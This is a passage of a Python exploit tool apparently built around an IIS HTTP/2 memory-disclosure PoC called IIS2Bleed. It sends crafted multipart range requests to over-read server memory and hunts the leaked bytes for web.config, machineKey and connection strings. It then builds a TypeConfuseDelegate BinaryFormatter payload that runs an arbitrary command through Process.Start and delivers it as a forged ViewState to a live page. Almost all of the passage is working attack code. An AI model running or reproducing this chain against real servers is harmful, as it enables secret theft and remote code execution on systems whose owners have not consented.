    """Locate an optional external genblob.exe: --harness > $I2B_HARNESS >
    <script_dir>/harness/genblob.exe. Only used when --harness is given."""
    candidates = []
    if explicit:
        candidates.append(Path(explicit))
    if os.environ.get("I2B_HARNESS"):
        candidates.append(Path(os.environ["I2B_HARNESS"]))
    candidates.append(Path(__file__).resolve().parent / "harness" / "genblob.exe")
    for c in candidates:
        if c.exists():
            return c
    return None


def gen_blob(command, harness=None, rawcmd=False):
    """Produce a TypeConfuseDelegate BinaryFormatter blob.

    Default: the native generator above. With --harness: an external mono
    genblob.exe (legacy path, kept for compatibility).
    """
    if harness is None:
        filename, arguments = split_command(command, rawcmd)
        log(f"[*] native TypeConfuseDelegate: Process.Start({filename!r}, "
            f"{arguments!r})")
        return build_tcd_blob(filename, arguments)
    harness = find_harness(harness)
    if harness is None:
        raise SystemExit("[!] --harness path not found")
    if not shutil.which("mono"):
        raise SystemExit("[!] --harness needs mono on PATH; omit --harness to "
                         "use the built-in generator")
    # harness signature: genblob.exe <command> <output.bf> [raw]
    with tempfile.NamedTemporaryFile(suffix=".bf", delete=False) as tf:
        out_path = tf.name
    argv = ["mono", str(harness), command, out_path]
    if rawcmd:
        argv.append("raw")
    r = subprocess.run(argv, capture_output=True, text=True, timeout=120)
    if r.returncode != 0:
        raise SystemExit(f"[!] blob generation failed:\n{r.stdout}\n{r.stderr}")
    sys.stderr.write(r.stdout)
    data = Path(out_path).read_bytes()
    try:
        os.unlink(out_path)
    except OSError:
        pass
    return data


# ==========================================================================
# Live-page HTTP helpers (GET page + POST forged ViewState)
# ==========================================================================

def _ssl_ctx(insecure):
    if insecure:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return ctx
    return ssl.create_default_context()


# One cookie jar for the whole run, so the GET that reads __VIEWSTATE and the
# POST that delivers the forged one share a session (ASP.NET_SessionId,
# anti-CSRF cookies, ViewStateUserKey tied to the session, ...).
_COOKIES = None
_OPENERS = {}


def _opener(insecure):
    global _COOKIES
    import http.cookiejar
    if _COOKIES is None:
        _COOKIES = http.cookiejar.CookieJar()
    if insecure not in _OPENERS:
        _OPENERS[insecure] = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(_COOKIES),
            urllib.request.HTTPSHandler(context=_ssl_ctx(insecure)))
    return _OPENERS[insecure]


def _http(req, url, insecure, timeout):
    try:
        with _opener(insecure).open(req, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace"), r.status
    except urllib.error.HTTPError as e:
        # Return the error body (yellow screen of death) instead of raising.
        return e.read().decode("utf-8", "replace"), e.code
    except ssl.SSLCertVerificationError as e:
        raise SystemExit(f"[!] TLS verification failed for {url}: {e}\n"
                         f"    Self-signed cert? Retry with --insecure")
    except (urllib.error.URLError, socket.timeout, ConnectionError, OSError) as e:
        reason = getattr(e, "reason", e)
        raise SystemExit(f"[!] request to {url} failed: {reason}")


def http_get(url, insecure=False, timeout=15):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    return _http(req, url, insecure, timeout)


def http_post(url, data, insecure=False, timeout=15):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body, headers={
        "User-Agent": UA,
        "Content-Type": "application/x-www-form-urlencoded"})
    return _http(req, url, insecure, timeout)


def extract_hidden(html):
    out = {}
    for m in re.finditer(
            r'name="(__VIEWSTATE|__VIEWSTATEGENERATOR|__EVENTVALIDATION|'
            r'__EVENTTARGET|__EVENTARGUMENT)"[^>]*value="([^"]*)"', html, re.I):
        out[m.group(1)] = m.group(2)
    # Some renderings put id="..." before value="..."
    for m in re.finditer(
            r'id="(__VIEWSTATE|__VIEWSTATEGENERATOR)"\s+value="([^"]*)"', html, re.I):
        out.setdefault(m.group(1), m.group(2))
    return out


def page_url(target, page_path):
    """Build an absolute URL for a page path against the target's scheme/host."""
    p = urlsplit(target if "//" in target else "//" + target, scheme="https")
    tls = p.scheme == "https"
    host = p.hostname
    port = p.port or (443 if tls else 80)
    if not page_path.startswith("/"):
        page_path = "/" + page_path
    return f"{'https' if tls else 'http'}://{format_authority(host, port, tls)}{page_path}"


# ==========================================================================
# HTTP/2 client (leak leg) — verbatim from the IIS2Bleed PoC
# ==========================================================================

def mk_h1_socket(host, port, tls, timeout=10.0, insecure=False):
    """Plain socket (no ALPN) for the HTTP/1.1 counter-probe."""
    raw = socket.create_connection((host, port), timeout=timeout)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    if tls:
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        return ctx.wrap_socket(raw, server_hostname=host)
    return raw


class H2Error(Exception):
    pass


class StreamReset(H2Error):
    """RST_STREAM — uncommitted page -> exception -> RST_STREAM. The connection
    usually stays usable; no sweep abort."""


@dataclass
class ResponseState:
    status: int | None = None
    headers: dict = field(default_factory=dict)
    body: bytearray = field(default_factory=bytearray)
    ended: bool = False


class H2Client:
    """Minimal HTTP/2 client (hyper-h2) with ALPN 'h2' over TLS."""

    def __init__(self, host, port, tls=True, timeout=15.0,
                 insecure=False, max_body=1024 * 1024):
        self.host, self.port, self.tls, self.timeout = host, port, tls, timeout
        self.insecure, self.max_body = insecure, max_body
        self.sock = self._connect()
        cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
        self.conn = h2.connection.H2Connection(config=cfg)
        self.conn.initiate_connection()
        self.conn.update_settings({h2.settings.SettingCodes.ENABLE_PUSH: 0})
        self._send(self.conn.data_to_send())
        self.conn.increment_flow_control_window(2 ** 26)
        self._send(self.conn.data_to_send())

    def _connect(self):
        raw = socket.create_connection((self.host, self.port), timeout=self.timeout)
        raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        if self.tls:
            ctx = ssl.create_default_context()
            if self.insecure:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            ctx.set_alpn_protocols(["h2"])
            try:
                s = ctx.wrap_socket(raw, server_hostname=self.host)
            except ssl.SSLError as e:
                raw.close()
                raise H2Error(f"TLS/ALPN handshake failed: {e}") from e
            proto = s.selected_alpn_protocol()
            if proto != "h2":
                s.close()
                raise H2Error(f"ALPN negotiated {proto!r} — target does not speak "
                              f"HTTP/2 over TLS. Only HTTP/2/3 are affected.")
            return s
        return raw

    def _send(self, data):
        if data:
            self.sock.sendall(data)

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass

    def _handle_event(self, event, stream_id, path, state):
        if isinstance(event, h2.events.ResponseReceived):
            if event.stream_id != stream_id:
                return
            for name, value in event.headers:
                if name == ":status":
                    state.status = int(value)
                else:
                    state.headers[name.lower()] = value
            try:
                self.conn.increment_flow_control_window(2 ** 24, stream_id=stream_id)
            except (h2.exceptions.StreamClosedError,
                    h2.exceptions.NoSuchStreamError):
                pass
            return

        if isinstance(event, h2.events.DataReceived):
            try:
                self.conn.acknowledge_received_data(
                    event.flow_controlled_length, event.stream_id)
            except (h2.exceptions.StreamClosedError,
                    h2.exceptions.NoSuchStreamError):
                pass
            if event.stream_id == stream_id:
                state.body.extend(event.data)
                if len(state.body) > self.max_body:
                    raise H2Error(f"response exceeded {self.max_body} bytes")
            return

        if isinstance(event, h2.events.StreamEnded):
            if event.stream_id == stream_id:
                state.ended = True
            return

        if isinstance(event, h2.events.StreamReset):
            if event.stream_id == stream_id:
                raise StreamReset(f"RST_STREAM (error 0x{event.error_code:x}) on {path}")
            return

        if isinstance(event, h2.events.ConnectionTerminated):
            raise H2Error(f"GOAWAY (error 0x{event.error_code:x})")

    def request(self, path, extra_headers=None, method="GET"):
        """One request, one stream. Returns (status, headers-dict, body)."""
        if not path.startswith("/") or "\r" in path or "\n" in path:
            raise ValueError(f"invalid request path: {path!r}")
        headers = [
            (":method", method),
            (":scheme", "https" if self.tls else "http"),
            (":authority", format_authority(self.host, self.port, self.tls)),
            (":path", path),
            ("user-agent", UA),
            ("accept", "*/*"),
            ("accept-encoding", "identity"),  # no gzip: leak bytes must arrive raw
        ]
        if extra_headers:
            headers.extend(extra_headers)

        sid = self.conn.get_next_available_stream_id()
        self.conn.send_headers(sid, headers, end_stream=True)
        self._send(self.conn.data_to_send())

        state = ResponseState()
        deadline = time.monotonic() + self.timeout
        while not state.ended:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise H2Error(f"request deadline exceeded for {path}")
            self.sock.settimeout(min(remaining, 0.5))
            try:
                data = self.sock.recv(65536)
            except TimeoutError:
                continue
            if not data:
                raise H2Error("connection closed by server")
            for event in self.conn.receive_data(data):
                self._handle_event(event, sid, path, state)
            self._send(self.conn.data_to_send())
        return state.status, state.headers, bytes(state.body)


# ==========================================================================
# Multipart / range evaluation (leak leg)
# ==========================================================================

def parse_multipart(body, content_type):
    m = re.search(r'(?:^|;)\s*boundary\s*=\s*(?:"([^"]+)"|([^;,\s]+))',
                  content_type or "", re.IGNORECASE)
    if not m:
        return None
    boundary = m.group(1) or m.group(2)
    delim = b"--" + boundary.encode()
    parts = []
    for raw_seg in body.split(delim):
        seg = raw_seg
        if seg.startswith(b"\r\n"):
            seg = seg[2:]
        if not seg or not seg.strip(b"\r\n"):
            continue
        if seg.startswith(b"--") and not seg[2:].strip(b" \t\r\n"):
            continue
        if seg.endswith(b"\r\n"):
            seg = seg[:-2]
        head, sep, data = seg.partition(b"\r\n\r\n")
        if not sep:
            return None
        crm = re.search(rb"Content-Range:\s*bytes\s+(\d+)-(\d+)/(\d+)", head, re.IGNORECASE)
        parts.append({
            "range": tuple(int(x) for x in crm.groups()) if crm else None,
            "data": data,
        })
    return parts


def find_stale_part(parts, requested_start, vehicle_body, response_body):
    """Require the exact request-bound two-part stale-count response."""
    size = len(vehicle_body)
    evidence = {
        "requested_start": requested_start,
        "vehicle_total": size,
        "vehicle_sha256": sha256_hex(vehicle_body),
        "response_body_length": len(response_body),
        "response_sha256": sha256_hex(response_body),
        "wrapped_range_seen": any(
            p.get("range") and p["range"][1] < p["range"][0]
            for p in (parts or [])),
    }
    if not parts or len(parts) != 2:
        return None, None, "expected exactly two multipart parts", evidence

    public = vehicle_body[requested_start:]
    public_hash = sha256_hex(public)
    normal, stale = parts
    evidence.update({
        "expected_public_length": len(public),
        "expected_public_sha256": public_hash,
        "part1_length": len(normal["data"]),
        "part1_sha256": sha256_hex(normal["data"]),
    })
    expected_normal = (requested_start, size - 1, size)
    if normal.get("range") != expected_normal:
        return None, None, "part 1 range is not request-bound", evidence
    if len(normal["data"]) != len(public) or \
            sha256_hex(normal["data"]) != public_hash:
        return None, None, "part 1 does not match vehicle[N:]", evidence

    expected_stale = (requested_start, (requested_start - 2) % (2 ** 64), size)
    evidence.update({
        "stale_part_index": 1,
        "stale_range": stale.get("range"),
        "stale_part_length": len(stale["data"]),
    })
    if stale.get("range") != expected_stale:
        return None, None, "part 2 is not the exact wrapped request range", evidence
    if len(stale["data"]) != size:
        return None, None, "wrapped part length does not equal vehicle size", evidence
    public_prefix = stale["data"][:len(public)]
    evidence["stale_public_prefix_sha256"] = sha256_hex(public_prefix)
    if sha256_hex(public_prefix) != public_hash:
        return None, None, "wrapped part prefix does not match vehicle[N:]", evidence
    return 1, stale, None, evidence


def scan_secrets(blob):
    hits = []
    for name, rx in SECRETS:
        for match in rx.finditer(blob):
            value = (match.group(0)
                     if name in ("machineKeyElement", "web.config")
                     else match.group(1))
            hits.append({"name": name, "value": value,
                         "offset": match.start(), "end": match.end()})
    return hits


# ==========================================================================
# HTTP/1.1 body framing + page fetch (leak leg / chain verification)
# ==========================================================================

def decode_chunked_body(wire_body, max_body):
    decoded = bytearray()
    position = 0
    while True:
        line_end = wire_body.find(b"\r\n", position)
        if line_end < 0:
            return None
        size_text = wire_body[position:line_end].split(b";", 1)[0].strip()
        if not size_text or not re.fullmatch(rb"[0-9A-Fa-f]+", size_text):
            return None
        size = int(size_text, 16)
        position = line_end + 2
        if size == 0:
            if wire_body[position:position + 2] == b"\r\n":
                return bytes(decoded)
            trailer_end = wire_body.find(b"\r\n\r\n", position)
            return bytes(decoded) if trailer_end >= 0 else None
        if len(decoded) + size > max_body:
            return None
        chunk_end = position + size
        if (chunk_end + 2 > len(wire_body)
                or wire_body[chunk_end:chunk_end + 2] != b"\r\n"):
            return None
        decoded.extend(wire_body[position:chunk_end])
        position = chunk_end + 2


def decode_h1_body(response, max_body):
    head, separator, body = response.partition(b"\r\n\r\n")
    if not separator or len(head) > 64 * 1024:
        return None
    headers = {}
    for line in head.split(b"\r\n")[1:]:
        name, colon, value = line.partition(b":")
        if colon:
            headers[name.strip().lower()] = value.strip()

    transfer_encoding = headers.get(b"transfer-encoding", b"")
    codings = [coding.strip().lower()
               for coding in transfer_encoding.split(b",") if coding.strip()]
    if codings:
        if codings[-1].split(b";", 1)[0] != b"chunked":
            return None
        return decode_chunked_body(body, max_body)

    content_length = headers.get(b"content-length")
    if content_length is not None:
        try:
            length = int(content_length)
        except ValueError:
            return None
        if length < 0 or length > max_body or len(body) < length:
            return None
        return body[:length]
    return body if len(body) <= max_body else None


def fetch_page(host, port, tls, path, timeout=10.0, insecure=False,
               max_body=1024 * 1024):
    """Single read-only GET over HTTP/1.1. Returns the body, or None."""
    sock = None
    try:
        sock = mk_h1_socket(host, port, tls, timeout=timeout, insecure=insecure)
        sock.sendall((f"GET {path} HTTP/1.1\r\n"
                      f"Host: {format_authority(host, port, tls)}\r\n"
                      f"User-Agent: {UA}\r\nAccept-Encoding: identity\r\n"
                      f"Connection: close\r\n\r\n").encode())
        buf = bytearray()
        wire_limit = max_body * 2 + 64 * 1024
        while True:
            chunk = sock.recv(16384)
            if not chunk:
                break
            if len(buf) + len(chunk) > wire_limit:
                return None
            buf.extend(chunk)
    except (OSError, ssl.SSLError):
        return None
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
    body = decode_h1_body(bytes(buf), max_body)
    if body is None:
        return None
    return body.decode("utf-8", "replace")


def h1_probe(host, port, tls, insecure=False):
    try:
        s = mk_h1_socket(host, port, tls, insecure=insecure)
        s.sendall((f"GET / HTTP/1.1\r\n"
                   f"Host: {format_authority(host, port, tls)}\r\n"
                   f"User-Agent: {UA}\r\nAccept-Encoding: identity\r\n"
                   f"Connection: close\r\n\r\n").encode())
        buf = b""
        while len(buf) < 16384:
            d = s.recv(8192)
            if not d:
                break
            buf += d
            if b"\r\n\r\n" in buf:
                break
        s.close()
        head = buf.split(b"\r\n\r\n", 1)[0].decode("latin1", "replace")
        lines = head.splitlines()
        status = lines[0] if lines else "?"
        hdrs = {}
        for ln in lines[1:]:
            if ":" in ln:
                k, v = ln.split(":", 1)
                hdrs[k.strip().lower()] = v.strip()
        return status, hdrs
    except (OSError, ssl.SSLError) as e:
        return f"HTTP/1.1 probe failed: {e}", {}


# ==========================================================================
# Target file planning (leak leg)
# ==========================================================================

_INVALID_83 = re.compile(r"[^A-Za-z0-9_!#$%&(){}@^`~']")


def short_8dot3(basename, index=1):
    base, _, ext = basename.partition(".")
    base = _INVALID_83.sub("", base).upper()
    ext = ext.upper()
    if 1 <= len(base) <= 8 and 0 < len(ext) <= 3:
        return f"{base}.{ext}" if ext else base
    b = base[:6] if len(base) > 8 else base
    e = ext[:3]
    return f"{b}~{index}.{e}" if e else f"{b}~{index}"


def file_request_candidates(path):
    path = "/" + path.lstrip("/")
    dirp, _, basename = path.rpartition("/")
    dirp = dirp if dirp else ""
    cands = []
    for idx in (1, 2):
        cands.append(f"{dirp}/{short_8dot3(basename, idx)}".replace("//", "/"))
    cands.append(path)
    seen, out = set(), []
    for c in cands:
        if c not in seen:
            seen.add(c)
            out.append(c)
    return out


def default_markers(path):
    ext = path.rsplit(".", 1)[-1].lower() if "." in path else ""
    if ext in ("config", "xml"):
        return [b"<configuration", b"<machineKey", b"<connectionStrings",
                b"<appSettings", b"<system.web", b"<?xml"]
    if ext == "aspx":
        return [b"<%", b"<!DOCTYPE", b"<html"]
    return []


def extract_file_regions(blob, marker, max_regions=8):
    regions = []
    for m in re.finditer(re.escape(marker), blob):
        start = m.start()
        i, gap, lo = start, 0, start
        while i > 0 and gap < 8:
            b = blob[i - 1]
            if (9 <= b <= 13) or (32 <= b < 127) or b >= 160:
                gap = 0
                lo = i - 1
            else:
                gap += 1
            i -= 1
        j, gap, hi = m.end(), 0, m.end()
        while j < len(blob) and gap < 8:
            b = blob[j]
            if (9 <= b <= 13) or (32 <= b < 127) or b >= 160:
                gap = 0
                hi = j + 1
            else:
                gap += 1
            j += 1
        regions.append(blob[lo:hi])
        if len(regions) >= max_regions:
            break
    return regions


# ==========================================================================
# Attack chain (leak leg)
# ==========================================================================

PROXY_HINT_HEADERS = ("via", "x-cache", "x-served-by", "x-proxy", "cf-ray",
                      "x-cdn", "x-varnish", "x-drupal-cache", "age")
DIAG_HEADERS = PROXY_HINT_HEADERS + ("server", "x-powered-by", "alt-svc",
                                     "accept-ranges", "etag", "last-modified",
                                     "x-aspnet-version")


def diag_line(hdr):
    interesting = {k: hdr[k] for k in DIAG_HEADERS if k in hdr}
    hints = [k for k in PROXY_HINT_HEADERS if k in hdr]
    return interesting, hints


class TrialState(Enum):
    SKIPPED = auto()
    COMPLETE = auto()
    CONFIRMED = auto()
    INCONCLUSIVE = auto()


@dataclass(frozen=True)
class TargetPlan:
    file_candidates: tuple
    expect_markers: tuple
    vehicles: tuple
    app_base: str = ""


_ASSET_REF_RE = re.compile(
    rb"""<(?:link|script|img|source)\b[^>]*?\b(?:href|src)\s*=\s*["']([^"'<>\s]+)["']""",
    re.IGNORECASE)
_CSS_URL_RE = re.compile(rb"""url\(\s*["']?([^"')\s]+)["']?\s*\)""", re.IGNORECASE)


def _same_origin_path(ref, page_path, host, port, tls):
    """Resolve an href/src against the page; return its path if same-origin."""
    base = f"{'https' if tls else 'http'}://{format_authority(host, port, tls)}{page_path}"
    absolute = urllib.parse.urljoin(base, ref.strip())
    parts = urlsplit(absolute)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        return None
    default_port = 443 if parts.scheme == "https" else 80
    if parts.hostname.lower() != host.lower() or (parts.port or default_port) != port:
        return None
    return parts.path or None


_PAGE_LINK_RE = re.compile(rb"""<a\b[^>]*?\bhref\s*=\s*["']([^"'<>\s]+)["']""",
                           re.IGNORECASE)
_PAGE_EXT = {"", ".aspx", ".asp", ".html", ".htm"}
# Never follow links that look like actions: the leak leg must stay read-only.
_UNSAFE_LINK_RE = re.compile(r"log_?out|sign_?out|delete|remove|cancel|unsubscribe|"
                             r"reset|disable|revoke|purge|drop|kill|shutdown|restart",
                             re.IGNORECASE)


def discover_linked_assets(cli, seed_paths, max_pages=10):
    """GET the seed pages, plus up to `max_pages` same-origin pages they link
    (one level deep), and return the static assets they reference
    (<link href>, <script src>, <img src>, inline url(...)) in document order.

    Read-only by construction: only plain page links are followed - no query
    strings, nothing that looks like an action (logout/delete/...). More pages
    means more vehicles: the block the target lands behind is often an asset
    that only one page uses (lab: an image linked from /about.aspx only)."""
    found, visited = [], []
    queue = [(seed, True) for seed in seed_paths]
    while queue:
        page, is_seed = queue.pop(0)
        if page in visited or (not is_seed and len(visited) - len(seed_paths) >= max_pages):
            continue
        visited.append(page)
        try:
            status, headers, body = cli.request(page)
        except StreamReset as error:
            log(f"[-] asset discovery: {page}: {error}")
            continue
        except (H2Error, OSError) as error:
            log(f"[-] asset discovery aborted at {page}: {error}")
            break
        if status != 200 or "html" not in headers.get("content-type", "").lower():
            if is_seed:
                log(f"[i] asset discovery: {page} -> HTTP {status} "
                    f"({headers.get('content-type', '?')}); no links taken")
            continue
        refs = [m.group(1) for m in _ASSET_REF_RE.finditer(body)]
        refs += [m.group(1) for m in _CSS_URL_RE.finditer(body)]
        for raw_ref in refs:
            path = _same_origin_path(raw_ref.decode("latin1", "replace"), page,
                                     cli.host, cli.port, cli.tls)
            if (path and os.path.splitext(path)[1].lower() in _STATIC_EXT
                    and path not in found):
                found.append(path)
        if not is_seed or max_pages <= 0:
            continue
        for m in _PAGE_LINK_RE.finditer(body):
            raw = m.group(1).decode("latin1", "replace").strip()
            if "?" in raw or raw.lower().startswith(("javascript:", "mailto:", "tel:")):
                continue
            path = _same_origin_path(raw.split("#", 1)[0], page,
                                     cli.host, cli.port, cli.tls)
            if (path and os.path.splitext(path)[1].lower() in _PAGE_EXT
                    and not _UNSAFE_LINK_RE.search(path)
                    and path not in visited
                    and all(path != q for q, _ in queue)):
                queue.append((path, False))
    if found:
        log(f"[*] Assets linked from {len(visited)} page(s) "
            f"({', '.join(visited[:6])}{', ...' if len(visited) > 6 else ''}): {found}")
    return found


def build_target_plan(args, base_path, discovered=()):
    short_names = [args.shortname] if args.shortname else SHORT_NAMES
    base_dir = base_path.rstrip("/")

    if args.file:
        file_paths = [p.strip() for p in args.file.split(",") if p.strip()]
        file_candidates, seen_candidates = [], set()
        for file_path in file_paths:
            full = (file_path if file_path.startswith("/")
                    else f"{base_dir}/{file_path.lstrip('/')}")
            candidates = []
            if args.shortname:
                directory, _, _basename = full.rpartition("/")
                candidates.append(f"{directory}/{args.shortname}".replace("//", "/"))
            candidates.extend(file_request_candidates(full))
            for candidate in candidates:
                if candidate not in seen_candidates:
                    seen_candidates.add(candidate)
                    file_candidates.append(candidate)

        if args.expect:
            expect_markers = [args.expect.encode()]
        else:
            expect_markers = []
            for file_path in file_paths:
                for marker in default_markers(file_path):
                    if marker not in expect_markers:
                        expect_markers.append(marker)
        log(f"[*] Target files: {', '.join(file_paths)}")
        log(f"[*] Request candidates: {file_candidates}")
        marker_text = ", ".join(m.decode() for m in expect_markers)
        log(f"[*] Expected markers: {marker_text or '(none)'}")
    else:
        file_candidates = [f"{base_dir}/{name}" for name in short_names]
        expect_markers = [b"<configuration", b"<machineKey",
                          b"<connectionStrings", b"<system.web"]
        log(f"[*] Target file: web.config under {base_dir or '/'} — "
            f"request candidates: {file_candidates}")

    # Application base: inferred from --page in chain mode, otherwise the target
    # URL path. The vehicle must be served by the SAME worker process (app pool)
    # as the target web.config, or the over-read can never land on it.
    app_base = getattr(args, "_app_base", None) or base_dir
    if args.vehicle:
        vehicles = ["/" + args.vehicle.lstrip("/")]
    else:
        # Pool: assets actually linked from the target pages first, then
        # well-known names scoped under the application base, then root names.
        # Order: in-app before out-of-app (different app pool = different
        # heap); within each, compressible CSS/JS before images (images are
        # usually kernel-cached). sorted() is stable, so discovered assets stay
        # ahead of guessed names within the same bucket.
        # Placement order: files the site's pages do NOT link (IIS leftovers
        # such as /iisstart.png, unused assets) are rarely requested, so they
        # are likely cold: caching one right before the target pull is what
        # puts the target behind it on a busy (warm) worker. Linked assets are
        # usually already cached by visitors, so they come after.
        def in_app(path):
            return not app_base or path.lower().startswith(app_base.lower() + "/")
        linked = set(discovered)
        scoped = [f"{app_base}{n}" for n in WELL_KNOWN_VEHICLES] if app_base else []
        pool = list(dict.fromkeys(list(discovered) + scoped + list(WELL_KNOWN_VEHICLES)))
        vehicles = sorted(pool, key=lambda p: (
            0 if in_app(p) else 1,
            1 if p in linked else 0,
            0 if _CACHEBUST else vehicle_rank(p)))
    log(f"[*] Vehicle candidates ({len(vehicles)}): {vehicles}\n")
    return TargetPlan(tuple(file_candidates), tuple(expect_markers),
                      tuple(vehicles), app_base)


def new_target_result(host, port):
    return {
        "target": f"{host}:{port}",
        "vulnerable_signature": False,
        "target_marker_observed": False,
        "viewstate_signing_key_verified": False,
        "application_path_validated": False,
        "leaks": {},
        "findings": [],
        "samples": [],
        "machine_key_assessments": [],
        "key_validation": [],
        "file_region_samples": [],
        "file_regions": [],
        "vehicles_tried": [],
    }


def per_sample_path(path, vehicle, n, default_ext=".bin"):
    root, ext = os.path.splitext(path)
    safe = re.sub(r"[^A-Za-z0-9._-]", "_", vehicle.strip("/")) or "vehicle"
    return f"{root}_{safe}_N{n}{ext or default_ext}"


def record_sample(result, args, vehicle, n, size, part_index,
                  stale, evidence, expect_markers):
    tail = stale["data"][-n:]
    sample = {
        "vehicle": vehicle, "n": n, "part_index": part_index,
        "public_prefix_length": size - n,
        "out_of_bounds_tail_length": len(tail),
        "out_of_bounds_tail_sha256": sha256_hex(tail),
        "evidence": evidence,
    }
    result["samples"].append(sample)
    log(f"[!] Exact stale-count primitive: bytes {n}-{n - 2}/{size}; "
        f"scanning only the final {len(tail)}-byte out-of-bounds tail")

    seen_findings = set()
    for hit in scan_secrets(tail):
        name, value = hit["name"], hit["value"]
        finding_key = (name, value)
        if finding_key in seen_findings:
            continue
        seen_findings.add(finding_key)
        shown = value.decode("utf-8", "replace")
        log(f"    [+] {name} at tail+{hit['offset']}: {shown[:200]}")
        values = result["leaks"].setdefault(name, [])
        if shown not in values:
            values.append(shown)
        result["findings"].append({
            "vehicle": vehicle, "n": n, "offset_in_tail": hit["offset"],
            "name": name, "value": shown,
        })

    for assessment in assess_machine_keys(tail):
        assessment.update({"vehicle": vehicle, "n": n})
        result["machine_key_assessments"].append(assessment)
        if assessment["explicit_key_pair_candidate"]:
            log("    [i] Explicit syntactic machine-key pair candidate found; "
                "not yet validated against the application (see --verify-page).")
        else:
            log("    [i] machineKey element presence only; no explicit "
                "validated key pair.")

    found_markers = [marker for marker in expect_markers if marker in tail]
    if found_markers:
        result["target_marker_observed"] = True
        regions, seen_regions = [], set()
        for marker in found_markers:
            for region in extract_file_regions(tail, marker):
                if region not in seen_regions:
                    seen_regions.add(region)
                    regions.append(region)
        result["file_region_samples"].append({
            "vehicle": vehicle, "n": n,
            "markers": [m.decode("utf-8", "replace") for m in found_markers],
            "regions": [r.decode("latin1") for r in regions],
        })
        result["file_regions"].extend(r.decode("latin1") for r in regions)
        log("    [+] Requested target marker found in this tail")

        if args.save_file and regions:
            file_path = per_sample_path(args.save_file, vehicle, n, ".txt")
            with open(file_path, "w", encoding="utf-8") as output:
                output.write("\n".join(r.decode("latin1") for r in regions))
            sample["saved_file"] = file_path
            log(f"    [*] Independent extracted region saved: {file_path}")

    if args.save_leak:
        tail_path = per_sample_path(args.save_leak, vehicle, n, ".bin")
        with open(tail_path, "wb") as output:
            output.write(tail)
        sample["saved_tail"] = tail_path
        log(f"    [*] Independent tail saved: {tail_path}")


def sweep_vehicle(cli, result, args, vehicle, vehicle_body, expect_markers):
    size = len(vehicle_body)
    stats = {"reqs": 0, "ok206": 0, "stale": 0, "reset": 0, "err": 0, "no206": 0,
             "single": 0, "bisect": 0}
    distances = [n for n in N_SWEEP if n < size]
    # Extend reach to (almost) the vehicle's own length: the target is not
    # always directly behind the vehicle (lab: web.config 59 KB behind a 125 KB
    # image, its machineKey another 12 KB in). Keep the in-bounds first part
    # >= MIN_VEHICLE bytes, the same small-part margin the vehicle floor keeps.
    reach = size - MIN_VEHICLE
    if distances and reach > distances[-1]:
        distances.append(reach)

    def read_at(n):
        """One over-read at distance n. Returns 'wrapped' (tail recorded),
        'reset', 'single', 'no206' or 'unwrapped'; H2Error (other than a
        stream reset) and OSError propagate."""
        stats["reqs"] += 1
        try:
            response = over_read(cli, vehicle, vehicle_body, n)
        except StreamReset as error:
            stats["reset"] += 1
            if args.verbose:
                log(f"    N={n}: {error}")
            return "reset"

        status, parts, index, stale, evidence, rejection = response
        if status != 206:
            stats["no206"] += 1
            if args.verbose:
                log(f"    N={n}: HTTP {status}; no vulnerability conclusion")
            return "no206"
        stats["ok206"] += 1
        if parts is None and "single_part_content_range" in evidence:
            stats["single"] += 1
            if args.verbose:
                log(f"    N={n}: 206, {rejection}")
            return "single"

        if args.verbose:
            log(f"    N={n}: 206, {len(parts or [])} part(s)")
            for part_number, part in enumerate(parts or [], 1):
                if part["range"]:
                    start, end, total = part["range"]
                    log(f"      part {part_number}: bytes {start}-{end}/{total} "
                        f"({len(part['data'])} B)")

        if stale is None:
            if args.verbose:
                log(f"      no exact request-bound wrapped range: {rejection}")
            return "unwrapped"

        stats["stale"] += 1
        result["vulnerable_signature"] = True
        record_sample(result, args, vehicle, n, size, index,
                      stale, evidence, expect_markers)
        return "wrapped"

    readable, resets = [], []
    try:
        for n in distances:
            outcome = read_at(n)
            if outcome == "wrapped":
                readable.append(n)
            elif outcome == "reset":
                resets.append(n)
            elif (outcome == "single" and stats["single"] >= 2
                  and stats["reqs"] == stats["single"]):
                # The vulnerable builder never answers with a clean single
                # part (lab: every user-mode trigger wrapped or reset). Two in a
                # row from the start = kernel-cache / non-vulnerable path.
                stats["stopped_early"] = True
                return stats, None

        # Reach recovery. A reset means the read ran into uncommitted memory.
        # The ladder's steps widen to 64 KB, so its last clean read can stop
        # far short of the end of readable memory (lab, 33 KB web.config: the
        # config began at tail+59 KB behind a 125 KB image, N=65536 read clean,
        # the next step N=124637 reset, and the machineKey sat at ~tail+71 KB).
        # Bisect between the furthest clean read and the first reset above it.
        if readable:
            lo = max(readable)
            above = [n for n in resets if n > lo]
            if above and min(above) - lo > BISECT_GRANULE:
                hi = min(above)
                log(f"    [*] N={hi} reset after a clean N={lo}: bisecting for "
                    f"the furthest readable tail")
                while hi - lo > BISECT_GRANULE and stats["bisect"] < BISECT_MAX:
                    mid = (lo + hi) // 2
                    stats["bisect"] += 1
                    outcome = read_at(mid)
                    if outcome == "wrapped":
                        lo = mid
                    elif outcome == "reset":
                        hi = mid
                    else:
                        break
                stats["reach"] = lo
                log(f"    [*] Furthest readable tail: N={lo} "
                    f"(+{stats['bisect']} bisection request(s))")
    except (H2Error, OSError) as error:
        stats["err"] += 1
        return stats, str(error)

    return stats, None


# Cache-busting (lab-verified): http.sys serves its kernel URI cache by exact
# URL, while IIS's user-mode file cache is keyed by physical path. A unique
# query string therefore misses the kernel cache (non-vulnerable range path)
# but is still served from the SAME user-mode buffer through the vulnerable
# range builder. This turns every static file - including kernel-cached
# images and IIS defaults - into a usable vehicle. Disable with --no-cachebust.
